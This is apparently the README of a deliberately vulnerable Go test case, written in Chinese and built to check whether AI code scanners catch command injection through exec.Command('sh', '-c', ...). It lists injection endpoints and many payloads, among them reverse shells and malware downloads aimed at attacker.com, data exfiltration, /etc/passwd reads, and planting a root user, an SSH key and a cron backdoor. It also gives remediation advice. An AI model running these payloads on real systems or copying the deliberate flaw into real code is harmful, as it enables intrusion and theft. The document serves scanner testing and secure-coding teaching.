# Golang 命令注入测试用例 01 - 无防护版本

## 📋 用例概述

**漏洞类型**: 命令注入 (Command Injection / OS Command Injection)
**防护状态**: ❌ 无防护
**业务场景**: 系统管理工具
**Sink点**: `exec.Command("sh", "-c", ...)` - Shell命令执行
**危险等级**: 🔴🔴 极严重（远程代码执行）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测到命令注入漏洞
2. ✅ 识别 `exec.Command` 配合 `sh -c` 的危险用法
3. ✅ 追踪从HTTP参数到命令执行的数据流
4. ✅ 理解命令注入的严重危害（RCE）

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/system_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求，提取命令参数
internal/service/system_service.go (服务层 - 传播过程)
    ↓ 命令构建，无任何验证
internal/util/executor.go (工具层 - Sink点)
    ↓ exec.Command("sh", "-c", cmd) 执行命令 [SINK]
internal/model/request.go (数据模型)
```

## 🔍 漏洞详情

### 核心漏洞

在 `internal/util/executor.go` 中使用 `sh -c` 执行用户输入的命令：

```go
// VULNERABLE CODE - 通过shell执行命令，用户输入直接拼接
func ExecuteCommand(command string) (string, error) {
    // ⭐ Sink点：使用 sh -c 执行命令
    cmd := exec.Command("sh", "-c", command)
    output, err := cmd.CombinedOutput()
    return string(output), err
}
```

### 漏洞特征

- ❌ 使用 `sh -c` 通过shell执行命令
- ❌ 用户输入直接拼接到命令字符串
- ❌ 无命令白名单
- ❌ 无参数验证
- ❌ 无特殊字符过滤
- ⚠️ 危害极大：可执行任意系统命令

## 📍 注入点列表

### 1. Ping主机接口
**端点**: `POST /api/system/ping`
**参数**: JSON body `{"host": "..."}`
**数据流**:
```
PingHost() → PingHost() → ExecuteCommand() → exec.Command("sh", "-c", ...)
```

**示例命令**:
```go
command := "ping -c 4 " + host
// 危险：host未验证
```

### 2. 快速Ping接口
**端点**: `GET /api/system/quick-ping`
**参数**: `host` (query参数)
**数据流**:
```
QuickPing() → QuickPing() → ExecuteCommand() → exec.Command("sh", "-c", ...)
```

### 3. 系统信息接口
**端点**: `GET /api/system/info`
**参数**: `type`, `filter`
**数据流**:
```
GetSystemInfo() → GetSystemInfo() → ExecuteCommand() → exec.Command("sh", "-c", ...)
```

**示例命令**:
```go
command := "ps aux | grep " + filter
// 危险：filter未验证
```

### 4. 自定义命令执行接口
**端点**: `POST /api/system/execute`
**参数**: JSON body `{"command": "...", "args": [...]}`
**数据流**:
```
ExecuteCommand() → ExecuteCommand() → ExecuteCommand() → exec.Command("sh", "-c", ...)
```

**示例命令**:
```go
command := baseCommand + " " + strings.Join(args, " ")
// 危险：完全未验证
```

## 🧪 测试用例

### Payload 1: 命令分隔符注入
```bash
# 使用 ; 分隔多条命令
POST /api/system/ping
{
  "host": "127.0.0.1; whoami"
}

# 执行的命令
sh -c "ping -c 4 127.0.0.1; whoami"
# 结果：先ping，再执行whoami
```

### Payload 2: 命令替换 &&
```bash
# 使用 && 条件执行
POST /api/system/ping
{
  "host": "127.0.0.1 && cat /etc/passwd"
}

# 执行的命令
sh -c "ping -c 4 127.0.0.1 && cat /etc/passwd"
# 结果：ping成功后读取密码文件
```

### Payload 3: 管道注入
```bash
# 使用 | 管道
POST /api/system/ping
{
  "host": "127.0.0.1 | nc attacker.com 1234 -e /bin/bash"
}

# 执行的命令
sh -c "ping -c 4 127.0.0.1 | nc attacker.com 1234 -e /bin/bash"
# 结果：反弹shell
```

### Payload 4: 命令替换 $()
```bash
# 使用命令替换
GET /api/system/info?type=process&filter=init$(cat /etc/passwd)

# 执行的命令
sh -c "ps aux | grep init$(cat /etc/passwd)"
# 结果：先执行cat /etc/passwd，结果作为grep参数
```

### Payload 5: 反引号命令替换
```bash
# 使用反引号
POST /api/system/execute
{
  "command": "echo",
  "args": ["test", "`whoami`"]
}

# 执行的命令
sh -c "echo test `whoami`"
# 结果：输出当前用户名
```

### Payload 6: 后台执行
```bash
# 使用 & 后台执行
POST /api/system/ping
{
  "host": "127.0.0.1 & curl http://attacker.com/malware.sh | sh &"
}

# 执行的命令
sh -c "ping -c 4 127.0.0.1 & curl http://attacker.com/malware.sh | sh &"
# 结果：后台下载并执行恶意脚本
```

### Payload 7: 换行符注入
```bash
# 使用换行符
POST /api/system/ping
{
  "host": "127.0.0.1\nwhoami\ncat /etc/passwd"
}

# 执行的命令
sh -c "ping -c 4 127.0.0.1
whoami
cat /etc/passwd"
# 结果：执行多条命令
```

### Payload 8: 注释绕过
```bash
# 使用 # 注释后续内容
POST /api/system/ping
{
  "host": "127.0.0.1; whoami #"
}

# 执行的命令
sh -c "ping -c 4 127.0.0.1; whoami #"
# 结果：执行whoami，#后的内容被注释
```

## 🎯 高危攻击场景

### 场景 1: 反弹Shell
```bash
POST /api/system/ping
{
  "host": "127.0.0.1; bash -i >& /dev/tcp/attacker.com/4444 0>&1"
}

# 获得服务器的交互式shell
```

### 场景 2: 下载并执行恶意脚本
```bash
POST /api/system/execute
{
  "command": "curl",
  "args": ["http://attacker.com/malware.sh", "-o", "/tmp/m.sh", "&&", "bash", "/tmp/m.sh"]
}
```

### 场景 3: 数据窃取
```bash
POST /api/system/ping
{
  "host": "127.0.0.1; tar czf - /etc /var/log | curl -X POST --data-binary @- http://attacker.com/exfil"
}

# 打包敏感目录并上传
```

### 场景 4: 添加后门用户
```bash
POST /api/system/execute
{
  "command": "echo",
  "args": ["'hacker:x:0:0::/root:/bin/bash' >> /etc/passwd"]
}

# 添加root权限用户
```

### 场景 5: 植入SSH公钥
```bash
POST /api/system/ping
{
  "host": "127.0.0.1; mkdir -p ~/.ssh && echo 'ssh-rsa AAAAB3...' >> ~/.ssh/authorized_keys"
}

# 允许攻击者SSH登录
```

### 场景 6: 定时任务后门
```bash
POST /api/system/execute
{
  "command": "echo",
  "args": ["'*/5 * * * * curl http://attacker.com/beacon' | crontab -"]
}

# 每5分钟执行一次恶意请求
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 远程代码执行 | 🔴🔴 极严重 | 可执行任意系统命令 |
| 权限提升 | 🔴 严重 | 可能提升到root权限 |
| 数据窃取 | 🔴 严重 | 可读取任意文件 |
| 系统破坏 | 🔴🔴 极严重 | 可删除文件、破坏系统 |
| 持久化访问 | 🔴 严重 | 可植入后门 |

## 🛡️ 修复建议

### ❌ 错误做法（当前代码）
```go
// 危险1: 使用 sh -c 执行命令
cmd := exec.Command("sh", "-c", "ping -c 4 " + host)
output, _ := cmd.CombinedOutput()

// 危险2: 直接拼接参数
command := baseCmd + " " + userInput

// 危险3: 通过shell执行
cmd := exec.Command("bash", "-c", userCommand)
```

### ✅ 正确做法 1: 使用参数数组（推荐）
```go
// 不使用 sh -c，直接传递参数
// 参数不会被shell解析
cmd := exec.Command("ping", "-c", "4", host)
output, err := cmd.CombinedOutput()

// Go会自动转义和处理参数，防止注入
```

### ✅ 正确做法 2: 命令白名单 + 参数验证
```go
// 白名单允许的命令
allowedCommands := map[string][]string{
    "ping": {"ping", "-c", "4"},
    "nslookup": {"nslookup"},
}

func ExecuteCommand(cmdName string, args []string) (string, error) {
    // 检查命令白名单
    cmdTemplate, ok := allowedCommands[cmdName]
    if !ok {
        return "", errors.New("command not allowed")
    }

    // 验证参数
    for _, arg := range args {
        if !isValidArg(arg) {
            return "", errors.New("invalid argument")
        }
    }

    // 构建命令（不使用sh -c）
    fullCmd := append(cmdTemplate, args...)
    cmd := exec.Command(fullCmd[0], fullCmd[1:]...)

    output, err := cmd.CombinedOutput()
    return string(output), err
}

func isValidArg(arg string) bool {
    // 严格验证参数格式
    // 例如，对于主机名：
    matched, _ := regexp.MatchString(`^[a-zA-Z0-9.-]+$`, arg)
    return matched
}
```

### ✅ 正确做法 3: 参数转义（不推荐，不如方法1）
```go
import "github.com/kballard/go-shellquote"

// 如果必须使用sh -c，至少要转义参数
escapedHost := shellquote.Join(host)
cmd := exec.Command("sh", "-c", "ping -c 4 " + escapedHost)

// 注意：仍然不如直接使用参数数组安全
```

### ✅ 正确做法 4: 使用专用库
```go
// 对于ping，使用专用的Go库而非系统命令
import "github.com/go-ping/ping"

func PingHost(host string) error {
    pinger, err := ping.NewPinger(host)
    if err != nil {
        return err
    }

    pinger.Count = 4
    err = pinger.Run()
    return err
}

// 避免完全执行系统命令
```

## 🚫 永远不要这样做

```go
// ❌ 极度危险的做法
cmd := exec.Command("sh", "-c", userInput)

// ❌ 同样危险
cmd := exec.Command("bash", "-c", command)

// ❌ 即使是PowerShell也一样危险（Windows）
cmd := exec.Command("powershell", "-Command", userInput)

// ❌ 命令拼接永远不安全
command := "systemctl " + action + " " + service
cmd := exec.Command("sh", "-c", command)
```

## 📁 文件清单

```
golang-command-injection-01/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── system_controller.go    # handler层，接收HTTP请求
    ├── service/
    │   └── system_service.go       # 服务层，命令构建
    ├── util/
    │   └── executor.go             # ⭐ 工具层，exec.Command执行 [SINK点]
    └── model/
        └── request.go              # 请求数据模型
```

## 🚀 运行方式

### 1. 安装依赖
```bash
cd golang-command-injection-01
go mod init commandinjection01
go mod tidy
```

### 2. 启动服务
```bash
go run main.go
```

服务将在 `http://localhost:8080` 启动

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ❌ 切勿在生产环境使用
> - ❌ 代码故意包含命令注入漏洞
> - ⚠️ 可能被用于获取服务器完全控制权
> - ⚠️ 危害极大，可导致系统完全沦陷
> - ✅ 仅用于测试AI代码扫描工具的检测能力
> - ✅ 建议在隔离的容器或虚拟机中运行

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 检测到命令注入漏洞
   - ✅ 标记为极严重/严重风险

2. **Sink点识别** (必须)
   - ✅ 识别 `exec.Command("sh", "-c", ...)` 为危险模式
   - ✅ 识别 `exec.Command("bash", "-c", ...)` 为危险模式
   - ✅ 区分安全用法 `exec.Command(cmd, args...)` 和危险用法

3. **数据流分析** (必须)
   - ✅ 追踪从HTTP参数到命令执行的完整数据流
   - ✅ 识别所有4个注入点

4. **风险说明** (推荐)
   - ✅ 说明可能导致远程代码执行
   - ✅ 提及反弹shell等攻击场景
   - ✅ 提供正确的修复建议

## 💡 关键洞察

**为什么 `sh -c` 如此危险？**

```go
// 危险用法
cmd := exec.Command("sh", "-c", "ping " + host)
// 用户输入: "127.0.0.1; whoami"
// 实际执行: sh -c "ping 127.0.0.1; whoami"
//          └─────────────┬─────────────┘
//                   shell会解析和执行

// 安全用法
cmd := exec.Command("ping", host)
// 用户输入: "127.0.0.1; whoami"
// 实际执行: ping "127.0.0.1; whoami"
//          └──────────┬──────────┘
//                 作为单个参数传递
//                 不会被shell解析
```

## 📚 相关资料

- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [Go exec.Command安全用法](https://pkg.go.dev/os/exec)
- [命令注入防护指南](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)

## 🔗 相关测试用例

- **golang-command-injection-02**: 命令注入有防护但可绕过版本
